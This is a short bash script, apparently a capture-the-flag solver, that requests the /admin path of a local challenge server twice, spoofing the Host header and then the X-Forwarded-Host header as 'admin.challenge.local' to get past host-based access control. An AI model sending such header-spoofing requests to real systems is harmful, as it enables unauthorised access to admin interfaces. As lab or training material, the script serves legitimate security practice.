#!/usr/bin/env bash
set -euo pipefail

TARGET="${1:-http://localhost:7453}"

echo "[+] Try Host header override"
curl -s -H 'Host: admin.challenge.local' "$TARGET/admin"

echo
echo "[+] Try X-Forwarded-Host override"
curl -s -H 'Host: challenge.local' -H 'X-Forwarded-Host: admin.challenge.local' "$TARGET/admin"
